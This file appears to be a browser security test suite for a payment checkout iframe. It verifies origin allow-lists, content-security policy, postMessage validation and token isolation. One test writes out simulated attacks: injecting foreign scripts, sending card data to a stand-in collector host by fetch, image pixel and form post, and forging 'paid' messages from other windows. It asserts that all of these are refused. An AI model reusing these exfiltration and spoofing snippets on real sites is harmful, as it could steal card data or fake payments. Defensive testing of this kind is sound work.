// Plan 98: who the payment frame and the page believe, in Chromium and WebKit.
// A page that the storefront does not list gets no frame and no answer of the
// engine. A message counts only from the exact window, at the exact origin, for
// the exact request. A script of another company never runs in the frame.
import { expect, it } from "vitest";

import {
  CHECKOUT_ORIGIN,
  PURIN_PAGE,
  SITE,
  STRANGER,
  buyerCheckout,
  readPayment,
  setSites,
} from "../checkout-desk.ts";
import { expectClean, inEachBrowser } from "./journeys.ts";
import { CARD } from "./provider-scripts.ts";
import {
  events,
  frameOf,
  frameWindow,
  openPage,
  openShop,
  pay,
  result,
  resultNow,
  screen,
  until,
  type Shop,
} from "./shop.ts";
import type { Frame, Page } from "./playwright.ts";

/** An order that no engine placed. */
const FORGED = {
  orderId: "order_forged",
  recoveryToken: "forged",
  recoveryExpiresAt: "2030-01-01T00:00:00.000Z",
};

const status = (value: object) => ({ type: "status", status: value });

/** A message as the SDK and the frame send it. */
function envelope(request: string, body: object) {
  return { channel: "purin-checkout-1", request, body };
}

/** The journey knows each request of the page, which no attacker does. */
async function recordRequests(shop: Shop): Promise<void> {
  await shop.context.addInitScript(`
    window.requests = [];
    const random = crypto.getRandomValues.bind(crypto);
    crypto.getRandomValues = (bytes) => {
      random(bytes);
      window.requests.push([...bytes].map((byte) => byte.toString(16).padStart(2, "0")).join(""));
      return bytes;
    };
  `);
  await openPage(shop.page);
}

async function requestNow(page: Page): Promise<string> {
  const request = await page.evaluate(
    () => (window as unknown as { requests: string[] }).requests.at(-1) ?? "",
  );
  expect(request).toMatch(/^[0-9a-f]{32}$/u);
  return request;
}

/** Another window inside the page. */
async function addWindow(
  page: Page,
  name: string,
  address: string,
): Promise<Frame> {
  await page.evaluate(
    ({ name, address }) => {
      const frame = document.createElement("iframe");
      frame.name = name;
      document.body.appendChild(frame);
      return new Promise((resolve) => {
        frame.onload = () => resolve(undefined);
        // A path that the checkout origin does not serve has no policy.
        frame.src = address;
      });
    },
    { name, address },
  );
  const frame = page.frames().find((item) => item.name() === name);
  if (frame === undefined) throw new Error(`No window ${name}`);
  return frame;
}

function tellPage(from: Frame, message: object): Promise<void> {
  return from.evaluate(
    (message) => window.parent.postMessage(message, "*"),
    message,
  );
}

inEachBrowser("the trust of the payment frame", (browser) => {
  it("opens for the sites of the storefront and for no other page", async () => {
    const shop = await openShop(browser());
    const { cafe, page } = shop;
    try {
      const yui = await buyerCheckout(cafe, "yui");
      for (const site of [SITE, PURIN_PAGE]) {
        await openPage(page, site);
        await pay(page, yui);
        await frameOf(page).getByLabel("Card", { exact: true }).waitFor();
      }
      expectClean(shop);

      // A page that the storefront does not list: the browser shows no frame,
      // and the page learns that the checkout cannot be paid there.
      await openPage(page, STRANGER);
      const before = shop.calls.filter((call) =>
        call.path.startsWith("/v1/"),
      ).length;
      await pay(page, yui);
      expect(await result(page)).toEqual({
        kind: "failed",
        reason: "unavailable",
      });
      expect(await page.locator("iframe").count()).toBe(0);
      expect(
        shop.calls.filter((call) => call.path.startsWith("/v1/")).length,
      ).toBe(before);
      expect(shop.violations.length).toBeGreaterThan(0);

      // The admin takes the site off the list: the frame that is open gets no
      // answer any more, and a new one does not open.
      await openPage(page, SITE);
      await pay(page, yui);
      await frameOf(page).getByLabel("Card", { exact: true }).waitFor();
      await setSites(cafe, 1, []);
      await frameOf(page).getByLabel("Card", { exact: true }).click();
      await screen(frameOf(page), "This order cannot be paid here");
      expect((await readPayment(cafe, yui)).state).toBe("open");
      expect(cafe.stripe.posts("/v1/payment_intents")).toBe(0);
    } finally {
      await shop.close();
    }
  });

  it("is refused by the engine also when the browser shows it", async () => {
    // A release that forgot the policy: each page can embed the frame.
    const shop = await openShop(browser(), {
      policy: (policy) =>
        policy.replace(/frame-ancestors .*$/u, "frame-ancestors *"),
    });
    const { cafe, page } = shop;
    try {
      const yui = await buyerCheckout(cafe, "yui");
      await openPage(page, STRANGER);
      await pay(page, yui);
      await screen(frameOf(page), "This order cannot be paid here");
      await frameOf(page).getByRole("button", { name: "Done" }).click();
      expect(await result(page)).toEqual({
        kind: "failed",
        reason: "unavailable",
      });
      const asked = shop.calls.filter((call) => call.path.startsWith("/v1/"));
      expect(asked.length).toBeGreaterThan(0);
      expect(asked.every((call) => call.status === 403)).toBe(true);
    } finally {
      await shop.close();
    }
  });

  it("believes no message of another window, origin or request", async () => {
    const shop = await openShop(browser());
    const { cafe, page } = shop;
    try {
      await recordRequests(shop);
      const ume = await buyerCheckout(cafe, "ume", 1);
      const other = await buyerCheckout(cafe, "other", 1);
      await pay(page, ume, {}, "inline");
      const frame = frameOf(page);
      await frame.getByLabel("Card", { exact: true }).check();
      await frame.getByLabel("Card number").waitFor();
      const own = await frameWindow(page);
      const request = await requestNow(page);
      const paid = status({ kind: "paid", order: FORGED });
      // Three more windows on the page: a stranger's, another one at the
      // checkout origin, and another one at the page's own origin.
      const [stranger, checkout, sibling] = await Promise.all(
        [`${STRANGER}/`, `${CHECKOUT_ORIGIN}/assets/`, `${SITE}/`].map(
          (address, index) => addWindow(page, `window${index}`, address),
        ),
      );
      if (!stranger || !checkout || !sibling) throw new Error("No window");

      // To the page: the right request, from each wrong window.
      await page.evaluate(
        (message) => window.postMessage(message, "*"),
        envelope(request, paid),
      );
      for (const from of [stranger, checkout, sibling])
        await tellPage(from, envelope(request, paid));
      // The right window and origin, with a wrong request or a wrong form.
      await tellPage(own, envelope("0".repeat(32), paid));
      await tellPage(own, envelope(request, status({ kind: "paid" })));
      await tellPage(own, { ...envelope(request, paid), channel: "other" });
      await page.waitForTimeout(400);
      expect(await resultNow(page)).toBeNull();

      // To the frame: another checkout, from each window but the page's.
      const open = {
        type: "open",
        checkoutId: other.checkoutId,
        token: other.token,
        presentation: "inline",
        layout: "list",
        methods: null,
        theme: {},
        locale: "en",
        payer: {},
      };
      const tellFrame = (from: Frame, named: string, body: object) =>
        from.evaluate(
          ({ message, origin }) => {
            for (let index = 0; index < window.parent.length; index += 1)
              window.parent[index]?.postMessage(message, origin);
          },
          { message: envelope(named, body), origin: CHECKOUT_ORIGIN },
        );
      for (const from of [stranger, sibling])
        for (const named of [request, "0".repeat(32)])
          for (const body of [{ type: "hello" }, open])
            await tellFrame(from, named, body);
      // From the page itself, with another request, and a second checkout with
      // the right one: a frame takes one checkout in its life.
      for (const named of ["1".repeat(32), request])
        await page.evaluate(
          ({ message, origin }) =>
            document
              .querySelector("iframe")
              ?.contentWindow?.postMessage(message, origin),
          { message: envelope(named, open), origin: CHECKOUT_ORIGIN },
        );
      await frame.getByLabel("Card number").fill(CARD.good);
      await frame.getByRole("button", { name: /^Pay/u }).click();
      const ended = await result(page);
      const placed = await readPayment(cafe, ume);
      if (placed.state !== "placed") throw new Error(placed.state);
      expect(ended).toMatchObject({
        kind: "paid",
        order: { orderId: placed.orderId },
      });
      expect((await readPayment(cafe, other)).state).toBe("open");
    } finally {
      await shop.close();
    }
  });

  it("does not believe the frame's own window at another origin", async () => {
    const shop = await openShop(browser());
    const { cafe, page } = shop;
    try {
      await recordRequests(shop);
      const kao = await buyerCheckout(cafe, "kao");
      await pay(page, kao, {}, "inline");
      await frameOf(page).getByLabel("Card", { exact: true }).waitFor();
      // Something sends the frame to a stranger's page. It is the same window,
      // and it knows each request of the page.
      await page.evaluate((address) => {
        const frame = document.querySelector("iframe");
        if (frame === null) throw new Error("No frame");
        return new Promise((resolve) => {
          frame.onload = () => resolve(undefined);
          frame.src = address;
        });
      }, `${STRANGER}/`);
      const stranger = page
        .frames()
        .find((item) => item.url().startsWith(STRANGER));
      if (stranger === undefined) throw new Error("No stranger");
      // The page's messages, with the buyer's token, never reach it.
      const heard = await stranger.evaluate(
        () =>
          new Promise<number>((resolve) => {
            let count = 0;
            window.addEventListener("message", () => {
              count += 1;
            });
            setTimeout(() => resolve(count), 700);
          }),
      );
      expect(heard).toBe(0);
      const request = await requestNow(page);
      await tellPage(stranger, envelope(request, { type: "ready" }));
      await tellPage(
        stranger,
        envelope(request, status({ kind: "paid", order: FORGED })),
      );
      await tellPage(
        stranger,
        envelope(request, status({ kind: "failed", reason: "expired" })),
      );
      await page.waitForTimeout(400);
      expect(await resultNow(page)).toBeNull();
      expect((await readPayment(cafe, kao)).state).toBe("open");
    } finally {
      await shop.close();
    }
  });

  it("runs no other script and calls no other host in the frame", async () => {
    const shop = await openShop(browser());
    const { cafe, page } = shop;
    try {
      const nao = await buyerCheckout(cafe, "nao");
      await pay(page, nao);
      const frame = frameOf(page);
      await frame.getByLabel("Card", { exact: true }).check();
      await frame.getByLabel("Card number").waitFor();
      expectClean(shop);
      // The frame's document loaded only its own script and Stripe.js.
      expect(shop.scripts).toEqual([
        {
          address: "https://js.stripe.com/clover/stripe.js",
          by: expect.stringMatching(/^https:\/\/checkout\.test\/frame\//u),
        },
      ]);
      const own = await frameWindow(page);
      // What an attacker who got into the frame would try.
      const tried = await own.evaluate(
        async (hosts) => {
          const outcome: Record<string, string> = {};
          const script = (
            name: string,
            change: (it: HTMLScriptElement) => void,
          ) =>
            new Promise<void>((resolve) => {
              const element = document.createElement("script");
              change(element);
              element.onload = () => {
                outcome[name] = "ran";
                resolve();
              };
              element.onerror = () => {
                outcome[name] = "refused";
                resolve();
              };
              document.head.appendChild(element);
              setTimeout(() => {
                outcome[name] ??= "refused";
                resolve();
              }, 500);
            });
          for (const host of hosts.scripts)
            await script(host, (it) => {
              it.src = `${host}/analytics.js`;
            });
          (window as unknown as { inline: boolean }).inline = false;
          const inline = document.createElement("script");
          inline.textContent = "window.inline = true;";
          document.head.appendChild(inline);
          outcome.inline = (window as unknown as { inline: boolean }).inline
            ? "ran"
            : "refused";
          for (const host of hosts.calls)
            outcome[`call ${host}`] = await fetch(`${host}/collect`, {
              method: "POST",
              mode: "no-cors",
              body: "card",
            }).then(
              () => "sent",
              () => "refused",
            );
          const image = new Image();
          outcome.image = await new Promise<string>((resolve) => {
            image.onload = () => resolve("sent");
            image.onerror = () => resolve("refused");
            image.src = `${hosts.calls[0]}/pixel.gif?card=1`;
          });
          return outcome;
        },
        {
          scripts: [
            "https://www.googletagmanager.com",
            "https://stranger.test",
            "https://bakery.test",
            "https://jsXstripe.com",
          ],
          calls: [
            "https://collector.test",
            "https://stranger.test",
            "https://bakery.test",
          ],
        },
      );
      expect(new Set(Object.values(tried))).toEqual(new Set(["refused"]));
      await own.evaluate((host) => {
        const form = document.createElement("form");
        form.action = `${host}/form`;
        form.method = "post";
        document.body.appendChild(form);
        form.submit();
      }, "https://collector.test");
      await page.waitForTimeout(500);
      expect(own.url()).toMatch(/^https:\/\/checkout\.test\/frame\//u);
      // Nothing left the frame for an address that the policy does not name.
      expect(shop.strays).toEqual([]);
      expect(
        shop.calls.every(({ path }) =>
          /^\/(?:frame|assets|v1\/public)\//u.test(path),
        ),
      ).toBe(true);
      expect((await readPayment(cafe, nao)).state).toBe("paying");
    } finally {
      await shop.close();
    }
  });

  it("gives the buyer's token to the engine only", async () => {
    const shop = await openShop(browser());
    const { cafe, page } = shop;
    try {
      const rei = await buyerCheckout(cafe, "rei");
      await pay(page, rei, {}, "inline");
      const frame = frameOf(page);
      await frame.getByLabel("Card", { exact: true }).check();
      await frame.getByLabel("Card number").fill(CARD.good);
      await frame.getByRole("button", { name: /^Pay/u }).click();
      await result(page);
      const own = await frameWindow(page);
      expect(own.url()).not.toContain(rei.token);
      const kept = await own.evaluate(() =>
        JSON.stringify([
          { ...localStorage },
          { ...sessionStorage },
          document.cookie,
        ]),
      );
      expect(kept).not.toContain(rei.token.slice(0, 40));
      const onPage = await page.evaluate(
        () => document.documentElement.outerHTML,
      );
      expect(onPage).not.toContain(rei.token.slice(0, 40));
      // The page's own pending notices came in order.
      await until("the payment was pending", async () =>
        (await events(page)).some(
          (event) => (event as { pending?: boolean }).pending === true,
        ),
      );
      expectClean(shop);
    } finally {
      await shop.close();
    }
  });

  it("understands a frame that is newer than the page", async () => {
    const shop = await openShop(browser());
    const { cafe, page } = shop;
    try {
      await recordRequests(shop);
      const mei = await buyerCheckout(cafe, "mei");
      await pay(page, mei, {}, "headless");
      await page.waitForFunction(() => "ready" in window);
      const own = await frameWindow(page);
      const request = await requestNow(page);
      const line = { title: "Tea", quantity: 1, lineTotalMinor: 100, sku: "T" };
      await tellPage(
        own,
        envelope(request, {
          type: "methods",
          summary: {
            amountDue: { amountMinor: 100, currency: "JPY", exact: true },
            lines: [line],
            charges: [
              { kind: "tip", amountMinor: 1 },
              { kind: "tax", amountMinor: 2 },
            ],
          },
          methods: [
            { method: "card", fields: [], icon: "card" },
            { method: "shells", fields: [] },
            { method: "konbini", fields: ["shoeSize"] },
          ],
          build: 7,
        }),
      );
      const order = async () =>
        (await events(page)).find(
          (event) => (event as { kind?: string }).kind === "order",
        );
      await until(
        "the page heard the order",
        async () => (await order()) !== undefined,
      );
      expect(await order()).toEqual({
        kind: "order",
        summary: {
          amountDue: { amountMinor: 100, currency: "JPY" },
          lines: [{ title: "Tea", quantity: 1, lineTotalMinor: 100 }],
          charges: [{ kind: "tax", amountMinor: 2 }],
        },
        methods: [{ method: "card", fields: [] }],
      });
      await tellPage(
        own,
        envelope(request, status({ kind: "failed", reason: "eclipse" })),
      );
      expect(await result(page)).toEqual({
        kind: "failed",
        reason: "unavailable",
      });
    } finally {
      await shop.close();
    }
  });
});
